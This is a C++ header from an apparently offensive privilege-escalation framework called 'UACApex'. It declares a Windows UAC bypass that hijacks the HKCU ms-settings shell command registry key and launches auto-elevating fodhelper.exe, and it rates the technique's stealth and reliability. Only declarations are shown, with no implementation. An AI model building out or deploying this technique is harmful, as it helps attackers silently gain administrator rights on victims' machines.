#pragma once
#ifndef FODHELPER_TECHNIQUE_H
#define FODHELPER_TECHNIQUE_H

#include "../techniques/technique_interface.h"

namespace UACApex {

// ==========================================================================
// FODHELPER TECHNIQUE
// Registry: HKCU\Software\Classes\ms-settings\Shell\Open\command
// Auto-elevates via fodhelper.exe (Windows Feature On-Demand Helper)
// Stealth: Medium (well-known but no UAC prompt)
// Works on: Windows 10/11 with default UAC settings
// ==========================================================================

class FodhelperTechnique : public IElevationTechnique {
public:
    bool            can_execute(const ExecutionContext& ctx) const override;
    ExecutionResult execute(const ExecutionContext& ctx) override;
    void            cleanup() override;

    std::string name()              const override { return "fodhelper"; }
    std::string version()           const override { return "1.0.0"; }
    std::string description()       const override {
        return "UAC bypass via fodhelper.exe ms-settings registry hijack";
    }
    int stealth_score()             const override { return 65; }
    int reliability_score()         const override { return 75; }
    std::vector<std::string> requirements() const override {
        return { "Windows 10/11", "UAC enabled", "Medium integrity" };
    }

private:
    static constexpr wchar_t REG_KEY[] =
        L"Software\\Classes\\ms-settings\\Shell\\Open\\command";

    bool write_payload(const std::wstring& cmd) const;
    bool launch_fodhelper() const;
    bool delete_payload() const;
};

} // namespace UACApex

#endif // FODHELPER_TECHNIQUE_H
